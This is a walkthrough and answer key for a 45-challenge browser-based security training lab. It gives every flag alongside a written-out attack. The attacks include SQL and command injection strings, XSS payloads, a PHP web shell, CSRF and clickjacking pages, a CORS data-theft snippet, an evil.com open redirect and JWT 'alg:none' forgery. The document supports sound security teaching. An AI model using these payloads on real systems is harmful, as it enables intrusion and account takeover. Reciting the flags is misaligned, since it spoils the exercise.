# VulnLab CTF — Challenge Walkthrough & Solutions

A browser-based Capture The Flag security training lab with **45 interactive vulnerability challenges**. No server required — everything runs in the browser.

---

## Table of Contents

1. [Injection (5)](#injection)
2. [XSS (5)](#xss)
3. [Authentication (5)](#authentication)
4. [Access Control (4)](#access-control)
5. [Misconfiguration (4)](#misconfiguration)
6. [Data Exposure (4)](#data-exposure)
7. [CSRF (2)](#csrf)
8. [File Upload (2)](#file-upload)
9. [Cryptography (3)](#cryptography)
10. [Client-Side (3)](#client-side)
11. [API Security (4)](#api-security)
12. [Advanced (4)](#advanced)

---

## Injection

### 1. SQL Injection — Login Bypass

| Field | Value |
|-------|-------|
| **Difficulty** | Beginner |
| **Points** | 100 |
| **Flag** | `FLAG{sql_1nj3ct10n_m4st3r}` |

**Description:** The login form is vulnerable to SQL injection. Bypass authentication without valid credentials.

**How to solve:**

The login query is constructed as:
```sql
SELECT * FROM users WHERE username='<input>' AND password='<input>'
```

Enter the following as the username (any password):
```
admin' OR '1'='1' --
```

This transforms the query into:
```sql
SELECT * FROM users WHERE username='admin' OR '1'='1' --' AND password='...'
```

The `OR '1'='1'` makes the WHERE clause always true, and `--` comments out the password check.

---

### 2. SQL Injection — Data Extraction

| Field | Value |
|-------|-------|
| **Difficulty** | Intermediate |
| **Points** | 200 |
| **Flag** | `FLAG{un10n_s3l3ct_m4st3r}` |

**Description:** The search feature uses unsanitized input in SQL. Extract hidden data using UNION-based injection.

**How to solve:**

Use a UNION SELECT to append data from the `users` table to the product results:
```sql
' UNION SELECT id,username,password,secret FROM users --
```

This works because UNION combines two result sets. The injected query pulls usernames, passwords, and secrets from the users table.

---

### 3. Command Injection

| Field | Value |
|-------|-------|
| **Difficulty** | Intermediate |
| **Points** | 200 |
| **Flag** | `FLAG{c0mm4nd_1nj3ct3d}` |

**Description:** The ping utility passes input directly to the system shell. Inject additional OS commands.

**How to solve:**

Chain commands using shell operators:
```bash
127.0.0.1; cat /etc/flag.txt
127.0.0.1 && whoami
127.0.0.1 | ls -la
```

The semicolon (`;`), double ampersand (`&&`), or pipe (`|`) allow executing arbitrary commands after the intended ping command.

---

### 4. HTML Injection

| Field | Value |
|-------|-------|
| **Difficulty** | Beginner |
| **Points** | 100 |
| **Flag** | `FLAG{html_1nj3ct3d}` |

**Description:** The feedback form renders user input without sanitization. Inject HTML to deface the page.

**How to solve:**

Enter raw HTML into the feedback field:
```html
<h1 style='color:red'>Hacked!</h1>
```

Since the input is rendered directly into the DOM without escaping, arbitrary HTML tags are interpreted by the browser.

---

### 5. Template Injection (SSTI)

| Field | Value |
|-------|-------|
| **Difficulty** | Advanced |
| **Points** | 300 |
| **Flag** | `FLAG{t3mpl4t3_1nj3ct3d}` |

**Description:** The greeting template evaluates expressions. Inject a template expression to extract data.

**How to solve:**

1. Confirm injection with a math expression:
   ```
   {{7*7}}
   ```
   If this renders `49`, the template engine evaluates expressions.

2. Extract the flag:
   ```
   {{config.secret}}
   ```

---

## XSS

### 6. Reflected XSS

| Field | Value |
|-------|-------|
| **Difficulty** | Beginner |
| **Points** | 100 |
| **Flag** | `FLAG{r3fl3ct3d_xss_p0p}` |

**Description:** Search results reflect your input without encoding. Execute JavaScript in the page context.

**How to solve:**

Enter one of these payloads in the search field:
```html
<img src=x onerror=alert('XSS')>
<script>alert(1)</script>
```

The search term is reflected directly into the page HTML without output encoding.

---

### 7. Stored XSS

| Field | Value |
|-------|-------|
| **Difficulty** | Intermediate |
| **Points** | 200 |
| **Flag** | `FLAG{st0r3d_xss_p3rs1st}` |

**Description:** The comment section stores and renders user input without sanitization. Plant a persistent payload.

**How to solve:**

Post a comment containing:
```html
<img src=x onerror="this.alt='XSS!'">
```

This payload is saved to the database and executes every time any user views the comments page.

---

### 8. DOM-Based XSS

| Field | Value |
|-------|-------|
| **Difficulty** | Advanced |
| **Points** | 300 |
| **Flag** | `FLAG{d0m_xss_m4n1p}` |

**Description:** The page reads a parameter and inserts it into the DOM via innerHTML without sanitization.

**How to solve:**

Enter this payload into the greeting input:
```html
<img src=x onerror="document.getElementById('dom-flag').textContent='Pwned'">
```

The value is placed directly into `innerHTML`, so event handlers execute and can manipulate the DOM.

---

### 9. XSS Filter Bypass

| Field | Value |
|-------|-------|
| **Difficulty** | Advanced |
| **Points** | 300 |
| **Flag** | `FLAG{f1lt3r_byp4ss3d}` |

**Description:** A basic XSS filter blocks `<script>` tags. Find an alternative vector to execute JavaScript.

**How to solve:**

The filter only checks for `<script>`. Use alternative elements with event handlers:
```html
<svg onload=alert(1)>
<img src=x onerror=alert(1)>
<body onload=alert(1)>
```

---

### 10. XSS Polyglot Challenge

| Field | Value |
|-------|-------|
| **Difficulty** | Advanced |
| **Points** | 400 |
| **Flag** | `FLAG{p0lygl0t_xss}` |

**Description:** Multiple filters are active. Craft a single payload that works across different contexts.

**How to solve:**

A polyglot payload that works in multiple injection contexts:
```
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//
```

Or simpler SVG-based payloads that bypass common filters through encoding tricks and alternative element handlers.

---

## Authentication

### 11. Weak Password Policy

| Field | Value |
|-------|-------|
| **Difficulty** | Beginner |
| **Points** | 100 |
| **Flag** | `FLAG{w3ak_p4ss_cr4ck3d}` |

**Description:** No rate limiting, no lockout, no password complexity. Brute force the login.

**How to solve:**

Try common passwords against known usernames:
- `john` / `password1`
- `admin` / `admin123`
- `jane` / `letmein`
- `guest` / `guest`

No rate limiting or lockout policy exists to prevent brute force attempts.

---

### 12. Predictable Session Tokens

| Field | Value |
|-------|-------|
| **Difficulty** | Intermediate |
| **Points** | 200 |
| **Flag** | `FLAG{pr3d1ct4bl3_t0k3n}` |

**Description:** Session tokens follow a predictable pattern. Predict the admin's token to hijack the session.

**How to solve:**

1. Generate several tokens and observe the pattern: `session_[userId]_[counter]`
2. Your token might be `session_2_1001`
3. Craft the admin's token: `session_1_[next_counter]`
4. Replace your session cookie with the predicted admin token.

---

### 13. Client-Side Credentials

| Field | Value |
|-------|-------|
| **Difficulty** | Beginner |
| **Points** | 100 |
| **Flag** | `FLAG{cl13nt_s1d3_l34k}` |

**Description:** Developer left credentials in the client-side source code. Find and use them.

**How to solve:**

View page source (Ctrl+U) and search for HTML comments:
```html
<!-- Admin: superadmin / s3cur3P@ss -->
```

Developers often leave debugging credentials in comments that are visible to anyone.

---

### 14. 2FA Bypass

| Field | Value |
|-------|-------|
| **Difficulty** | Advanced |
| **Points** | 300 |
| **Flag** | `FLAG{2fa_byp4ss3d}` |

**Description:** Two-factor authentication is implemented but the verification can be skipped.

**How to solve:**

The 2FA check is performed entirely client-side:
- Find and enable the hidden "Skip 2FA" button via DevTools
- Or modify the step parameter to skip the verification step
- Or simply call the authenticated endpoint directly — the server doesn't re-verify 2FA status

---

### 15. Insecure Password Reset

| Field | Value |
|-------|-------|
| **Difficulty** | Intermediate |
| **Points** | 200 |
| **Flag** | `FLAG{p4ss_r3s3t_fl4w}` |

**Description:** The password reset uses a predictable token. Predict the reset token for another user.

**How to solve:**

1. Request a reset for your own account and observe the response includes a timestamp
2. The token formula is: `MD5(username + timestamp)`
3. Request a reset for the victim, note the timestamp from the response
4. Compute: `MD5("admin" + timestamp)` to get the admin's reset token
5. Use that token to reset the admin's password

---

## Access Control

### 16. IDOR — User Profile Access

| Field | Value |
|-------|-------|
| **Difficulty** | Beginner |
| **Points** | 100 |
| **Flag** | `FLAG{1d0r_acc3ss_gr4nt3d}` |

**Description:** Change the user ID parameter to access other users' profiles and secrets.

**How to solve:**

Your profile URL is `/profile?id=2`. Simply change the ID:
- `/profile?id=1` → Admin's profile (balance: $99,999, secrets, SSN)
- `/profile?id=3` → Jane's profile
- `/profile?id=5` → Developer account

No authorization check verifies you own the requested resource.

---

### 17. Privilege Escalation

| Field | Value |
|-------|-------|
| **Difficulty** | Intermediate |
| **Points** | 200 |
| **Flag** | `FLAG{priv_3sc_succ3ss}` |

**Description:** You're a regular user. The role check is client-side only. Escalate to admin.

**How to solve:**

The role is sent as a parameter you control. In the role selector dropdown or request body, change:
```
role: "user"  →  role: "admin"
```

Authorization is enforced purely client-side — the server trusts whatever role value is submitted.

---

### 18. Forced Browsing

| Field | Value |
|-------|-------|
| **Difficulty** | Beginner |
| **Points** | 100 |
| **Flag** | `FLAG{f0rc3d_br0ws1ng}` |

**Description:** Hidden pages exist that aren't linked in navigation. Discover and access them.

**How to solve:**

1. Access `/robots.txt` to find disallowed paths
2. Try common hidden paths:
   - `/admin`
   - `/admin/dashboard`
   - `/.env`
   - `/backup`
   - `/api/debug`
3. Navigate to `/admin/dashboard` to find the flag

---

### 19. HTTP Method Tampering

| Field | Value |
|-------|-------|
| **Difficulty** | Intermediate |
| **Points** | 200 |
| **Flag** | `FLAG{m3th0d_t4mp3r3d}` |

**Description:** The admin endpoint blocks GET requests but forgets to block other HTTP methods.

**How to solve:**

```
GET /admin → 403 Forbidden
POST /admin → 200 OK (flag!)
PUT /admin → 200 OK (flag!)
```

Use DevTools console or Burp Suite:
```javascript
fetch('/admin', { method: 'POST' }).then(r => r.text()).then(console.log)
```

---

## Misconfiguration

### 20. Debug Mode Enabled

| Field | Value |
|-------|-------|
| **Difficulty** | Beginner |
| **Points** | 100 |
| **Flag** | `FLAG{d3bug_m0d3_l34k}` |

**Description:** The app is in debug mode. Trigger an error to expose sensitive stack traces and environment variables.

**How to solve:**

Submit non-numeric data in the order ID field. The debug mode error response includes:
- Full stack traces
- Environment variables
- Database connection strings
- The flag in the exposed config

---

### 21. Default Credentials

| Field | Value |
|-------|-------|
| **Difficulty** | Beginner |
| **Points** | 100 |
| **Flag** | `FLAG{d3f4ult_cr3ds}` |

**Description:** The admin panel uses default credentials that were never changed after installation.

**How to solve:**

Login with factory defaults:
- `admin` / `admin123`

Other common defaults to try: `root/root`, `admin/password`, `admin/admin`

---

### 22. Exposed robots.txt

| Field | Value |
|-------|-------|
| **Difficulty** | Beginner |
| **Points** | 100 |
| **Flag** | `FLAG{r0b0ts_3xp0s3d}` |

**Description:** The robots.txt reveals hidden directories and sensitive paths meant to be secret.

**How to solve:**

Navigate to `/robots.txt`. It lists:
```
Disallow: /admin/
Disallow: /backup/
Disallow: /.env
Disallow: /api/debug
```

These "hidden" paths are now exposed to any attacker who checks this file.

---

### 23. CORS Misconfiguration

| Field | Value |
|-------|-------|
| **Difficulty** | Intermediate |
| **Points** | 200 |
| **Flag** | `FLAG{c0rs_w1d3_0p3n}` |

**Description:** The API uses `Access-Control-Allow-Origin: *` allowing any website to read responses.

**How to solve:**

Check response headers:
```
Access-Control-Allow-Origin: *
```

This means any malicious website can make authenticated requests and read the response data:
```javascript
// Attacker's site can steal data:
fetch('https://vulnlab.io/api/users', { credentials: 'include' })
  .then(r => r.json())
  .then(data => sendToAttacker(data))
```

---

## Data Exposure

### 24. Plaintext Password Storage

| Field | Value |
|-------|-------|
| **Difficulty** | Beginner |
| **Points** | 100 |
| **Flag** | `FLAG{pl41nt3xt_p4ss}` |

**Description:** The API returns user data including passwords stored and transmitted in plaintext.

**How to solve:**

Call the user API endpoint:
```
GET /api/users
```

Response includes passwords in cleartext:
```json
{ "username": "admin", "password": "admin123", "role": "admin" }
```

---

### 25. Exposed API Keys

| Field | Value |
|-------|-------|
| **Difficulty** | Beginner |
| **Points** | 100 |
| **Flag** | `FLAG{4p1_k3y_3xp0s3d_1n_cl13nt}` |

**Description:** API keys and secrets are hardcoded in client-side JavaScript configuration.

**How to solve:**

Open DevTools → Sources tab, or search the page source for keywords like `key`, `secret`, `token`:
```javascript
config: {
  api_key: "sk-FLAG{4p1_k3y_3xp0s3d_1n_cl13nt}",
  db_password: "FLAG{h4rdc0d3d_cr3d3nt14ls}",
  jwt_secret: "super-secret-jwt-key-123",
}
```

---

### 26. Sensitive HTML Comments

| Field | Value |
|-------|-------|
| **Difficulty** | Beginner |
| **Points** | 100 |
| **Flag** | `FLAG{c0mm3nt_l34kag3}` |

**Description:** Developers left sensitive credentials and internal URLs in HTML comments.

**How to solve:**

Right-click → View Page Source (Ctrl+U) and search for `<!--`:
```html
<!-- DB: postgres://admin:FLAG{c0mm3nt_l34kag3}@internal-db:5432 -->
<!-- TODO: Remove before production -->
```

---

### 27. Error Message Information Leak

| Field | Value |
|-------|-------|
| **Difficulty** | Intermediate |
| **Points** | 200 |
| **Flag** | `FLAG{3rr0r_l34k}` |

**Description:** Detailed error messages reveal internal system architecture and file paths.

**How to solve:**

Trigger errors by sending unexpected input (special characters, wrong data types, empty values). The verbose error response reveals:
- Database type and version
- Server OS information
- Full file paths (`/var/www/app/server.js:42`)
- Internal IP addresses
- The flag in the stack trace

---

## CSRF

### 28. Missing CSRF Token

| Field | Value |
|-------|-------|
| **Difficulty** | Intermediate |
| **Points** | 200 |
| **Flag** | `FLAG{csrf_n0_t0k3n}` |

**Description:** The password change form has no CSRF protection. An attacker page could change your password.

**How to solve:**

The form lacks CSRF tokens, Origin validation, and SameSite cookies. An attacker can host:
```html
<form action="https://vulnlab.io/change-password" method="POST" id="csrf">
  <input type="hidden" name="new_password" value="hacked123">
</form>
<script>document.getElementById('csrf').submit();</script>
```

If a logged-in user visits this page, their password is changed without consent.

---

### 29. State Change via GET

| Field | Value |
|-------|-------|
| **Difficulty** | Beginner |
| **Points** | 100 |
| **Flag** | `FLAG{g3t_st4t3_ch4ng3}` |

**Description:** Critical actions like account deletion use GET requests instead of POST.

**How to solve:**

The delete endpoint uses GET: `/api/delete?user=john`

An attacker embeds this in any page:
```html
<img src="https://vulnlab.io/api/delete?user=john">
```

The browser automatically makes the GET request, deleting the account. State-changing operations should never use GET.

---

## File Upload

### 30. Unrestricted File Upload

| Field | Value |
|-------|-------|
| **Difficulty** | Intermediate |
| **Points** | 200 |
| **Flag** | `FLAG{unr3str1ct3d_upl04d}` |

**Description:** The upload accepts any file type including executables. No server-side validation.

**How to solve:**

1. Create a malicious file: `shell.php`
   ```php
   <?php system($_GET['cmd']); ?>
   ```
2. Upload it — only client-side JavaScript validates the extension
3. Bypass by:
   - Disabling JavaScript
   - Intercepting the request with Burp and changing the filename
   - Using curl to upload directly
4. Access `https://vulnlab.io/uploads/shell.php?cmd=whoami`

---

### 31. Path Traversal in Upload

| Field | Value |
|-------|-------|
| **Difficulty** | Advanced |
| **Points** | 300 |
| **Flag** | `FLAG{p4th_tr4v3rs4l}` |

**Description:** Filenames aren't sanitized. Use `../` sequences to write files outside the upload directory.

**How to solve:**

Upload a file with a crafted filename:
```
../../config/settings.php
```

The server uses the filename directly in the path:
```python
save_path = "/var/www/uploads/" + filename
# Becomes: /var/www/uploads/../../config/settings.php
# Resolves to: /var/www/config/settings.php
```

This allows overwriting critical application files.

---

## Cryptography

### 32. Weak Hashing (MD5)

| Field | Value |
|-------|-------|
| **Difficulty** | Intermediate |
| **Points** | 200 |
| **Flag** | `FLAG{md5_cr4ck3d}` |

**Description:** Passwords hashed with unsalted MD5. Crack them using known hash databases.

**How to solve:**

Common MD5 hashes (unsalted) can be cracked instantly:
| Hash | Plaintext |
|------|-----------|
| `e10adc3949ba59abbe56e057f20f883e` | `123456` |
| `5f4dcc3b5aa765d61d8327deb882cf99` | `password` |

Tools: [CrackStation](https://crackstation.net), hashcat, John the Ripper.

MD5 is broken — always use bcrypt/argon2 with unique salts.

---

### 33. Encoding ≠ Encryption (Base64)

| Field | Value |
|-------|-------|
| **Difficulty** | Beginner |
| **Points** | 100 |
| **Flag** | `FLAG{b4s364_1s_n0t_3ncrypt10n}` |

**Description:** The developer "encrypted" data using Base64 encoding. Decode it to reveal secrets.

**How to solve:**

Find the "encrypted" string:
```
RkxBR3tiNHMzNjRfMXNfbjB0XzNuY3J5cHQxMG59
```

Decode in browser console:
```javascript
atob('RkxBR3tiNHMzNjRfMXNfbjB0XzNuY3J5cHQxMG59')
// → "FLAG{b4s364_1s_n0t_3ncrypt10n}"
```

Base64 is **encoding** (reversible by design), not encryption.

---

### 34. Hardcoded Encryption Key

| Field | Value |
|-------|-------|
| **Difficulty** | Intermediate |
| **Points** | 200 |
| **Flag** | `FLAG{h4rdc0d3d_k3y_f0und}` |

**Description:** The encryption key is hardcoded in the source code. Find and use it to decrypt data.

**How to solve:**

Search the source code for keywords like `key`, `secret`, `encrypt`:
```javascript
const ENCRYPTION_KEY = "MyS3cr3tK3y!";
```

Use this key to decrypt the protected data. Hardcoded keys in client-side code are visible to everyone.

---

## Client-Side

### 35. Hidden Form Fields

| Field | Value |
|-------|-------|
| **Difficulty** | Beginner |
| **Points** | 100 |
| **Flag** | `FLAG{h1dd3n_f13ld_h4ck}` |

**Description:** The checkout uses hidden fields for price. Modify them with DevTools before submitting.

**How to solve:**

1. Open DevTools (F12) → Elements tab
2. Find hidden input fields:
   ```html
   <input type="hidden" name="price" value="49.99">
   <input type="hidden" name="discount" value="0">
   ```
3. Change values:
   ```html
   <input type="hidden" name="price" value="0.01">
   <input type="hidden" name="discount" value="100">
   ```
4. Submit the form — server trusts client-provided values

---

### 36. JS-Only Validation

| Field | Value |
|-------|-------|
| **Difficulty** | Beginner |
| **Points** | 100 |
| **Flag** | `FLAG{js_v4l1d4t10n_byp4ss}` |

**Description:** Form validation happens only in JavaScript with no server-side backup. Bypass it.

**How to solve:**

Option 1 — Disable JavaScript in browser settings and submit the form.

Option 2 — Override validation in console:
```javascript
document.getElementById('submit-btn').disabled = false;
```

Option 3 — Remove the `onsubmit` handler:
```javascript
document.querySelector('form').onsubmit = null;
```

---

### 37. Price Tampering

| Field | Value |
|-------|-------|
| **Difficulty** | Intermediate |
| **Points** | 200 |
| **Flag** | `FLAG{pr1c3_t4mp3r3d}` |

**Description:** Shopping cart calculates totals client-side. Modify prices before checkout.

**How to solve:**

1. Open DevTools → Elements or Console
2. Find price elements or JavaScript variables storing prices
3. Modify them:
   ```javascript
   // In console
   document.querySelectorAll('.price').forEach(el => el.value = '0.01');
   ```
4. Click checkout — the server processes the tampered totals

---

## API Security

### 38. Broken Object-Level Authorization (BOLA)

| Field | Value |
|-------|-------|
| **Difficulty** | Intermediate |
| **Points** | 200 |
| **Flag** | `FLAG{b0la_4cc3ss}` |

**Description:** The API doesn't verify if you own the requested resource. Access other users' data.

**How to solve:**

Your endpoint: `GET /api/users/2/profile`

Simply change the ID:
```
GET /api/users/1/profile  → Admin's full profile
GET /api/users/3/profile  → Jane's data
GET /api/users/5/profile  → Developer account
```

The API never checks if the authenticated user has permission to access the requested user ID.

---

### 39. Mass Assignment

| Field | Value |
|-------|-------|
| **Difficulty** | Advanced |
| **Points** | 300 |
| **Flag** | `FLAG{m4ss_4ss1gn3d}` |

**Description:** The API accepts extra fields not in the form. Add hidden fields to escalate privileges.

**How to solve:**

The profile update form sends `{name, email}`. Add extra fields:
```javascript
fetch('/api/users/2', {
  method: 'PUT',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({
    name: "John",
    email: "john@example.com",
    role: "admin",        // Extra field!
    isAdmin: true         // Extra field!
  })
})
```

The API blindly applies all fields to the user object without a whitelist.

---

### 40. Excessive Data Exposure

| Field | Value |
|-------|-------|
| **Difficulty** | Beginner |
| **Points** | 100 |
| **Flag** | `FLAG{3xc3ss1v3_d4t4}` |

**Description:** The API returns all fields including sensitive data that the frontend doesn't need.

**How to solve:**

```
GET /api/users
```

Response includes everything:
```json
{
  "username": "admin",
  "password": "admin123",
  "ssn": "123-45-6789",
  "secret": "FLAG{...}",
  "phone": "+1-555-0100"
}
```

The API should only return fields needed by the frontend (principle of least privilege).

---

### 41. No Rate Limiting

| Field | Value |
|-------|-------|
| **Difficulty** | Intermediate |
| **Points** | 200 |
| **Flag** | `FLAG{n0_r4t3_l1m1t}` |

**Description:** The API has no rate limiting. Send unlimited requests for brute force or DoS attacks.

**How to solve:**

Send rapid-fire login attempts:
```javascript
for (let i = 0; i < 100; i++) {
  fetch('/api/login', {
    method: 'POST',
    body: JSON.stringify({ user: 'admin', pass: passwords[i] })
  });
}
```

No cooldown, no CAPTCHA, no account lockout. All 100 requests succeed without throttling.

---

## Advanced

### 42. Open Redirect

| Field | Value |
|-------|-------|
| **Difficulty** | Intermediate |
| **Points** | 200 |
| **Flag** | `FLAG{0p3n_r3d1r3ct}` |

**Description:** The login page redirect parameter accepts arbitrary URLs. Redirect users to malicious sites.

**How to solve:**

Normal flow: `/login?redirect=/dashboard`

Exploit:
```
/login?redirect=https://evil.com/phishing
```

The app redirects without validating the target URL. Used in phishing: victim sees the legitimate login, then gets redirected to a look-alike site that steals credentials.

---

### 43. Clickjacking

| Field | Value |
|-------|-------|
| **Difficulty** | Intermediate |
| **Points** | 200 |
| **Flag** | `FLAG{cl1ckj4ck3d}` |

**Description:** No X-Frame-Options or CSP frame-ancestors header. The page can be embedded in malicious iframes.

**How to solve:**

Check response headers — missing:
- `X-Frame-Options: DENY`
- `Content-Security-Policy: frame-ancestors 'none'`

An attacker creates:
```html
<style>
  iframe { opacity: 0; position: absolute; top: 0; left: 0; width: 100%; height: 100%; }
</style>
<button>Click here to win a prize!</button>
<iframe src="https://vulnlab.io/delete-account"></iframe>
```

The user clicks the visible button but actually clicks the invisible iframe action.

---

### 44. JWT Token Manipulation

| Field | Value |
|-------|-------|
| **Difficulty** | Advanced |
| **Points** | 300 |
| **Flag** | `FLAG{jwt_m4n1pul4t3d}` |

**Description:** The JWT uses a weak algorithm. Decode, modify the role claim, and re-encode.

**How to solve:**

1. Decode the JWT (it's just Base64):
   ```javascript
   // JWT: header.payload.signature
   JSON.parse(atob(token.split('.')[1]))
   // → { "sub": "2", "role": "user", "iat": 1700000000 }
   ```

2. Modify the payload:
   ```javascript
   const payload = btoa(JSON.stringify({ sub: "2", role: "admin", iat: 1700000000 }));
   ```

3. Set algorithm to `none` (no signature verification):
   ```javascript
   const header = btoa(JSON.stringify({ alg: "none", typ: "JWT" }));
   const token = `${header}.${payload}.`;
   ```

4. Use the forged token — the server doesn't validate signatures.

---

### 45. Race Condition

| Field | Value |
|-------|-------|
| **Difficulty** | Advanced |
| **Points** | 300 |
| **Flag** | `FLAG{r4c3_c0nd1t10n}` |

**Description:** The coupon system has a TOCTOU (Time of Check to Time of Use) race condition. Redeem the same coupon multiple times.

**How to solve:**

The server logic:
```
1. Check if coupon is unused  → Yes
2. Apply discount             → Done
3. Mark coupon as used        → Done
```

Between steps 1 and 3, concurrent requests can all pass the "unused" check:
```javascript
// Send 10 simultaneous requests
const promises = Array(10).fill().map(() =>
  fetch('/api/redeem', {
    method: 'POST',
    body: JSON.stringify({ coupon: 'DISCOUNT50' })
  })
);
await Promise.all(promises);
// Multiple succeed because the check isn't atomic
```

---

## Summary

| Category | Challenges | Total Points |
|----------|-----------|-------------|
| Injection | 5 | 900 |
| XSS | 5 | 1,300 |
| Authentication | 5 | 900 |
| Access Control | 4 | 600 |
| Misconfiguration | 4 | 500 |
| Data Exposure | 4 | 500 |
| CSRF | 2 | 300 |
| File Upload | 2 | 500 |
| Cryptography | 3 | 500 |
| Client-Side | 3 | 400 |
| API Security | 4 | 800 |
| Advanced | 4 | 1,000 |
| **Total** | **45** | **8,700** |

---

## How to Run

1. Open `index.html` in any modern browser
2. No installation, no server, no dependencies needed
3. Select a challenge from the dashboard
4. Read the description, use the hint if stuck
5. Exploit the vulnerability to capture the flag

---

*Built for educational purposes. Practice responsibly.*
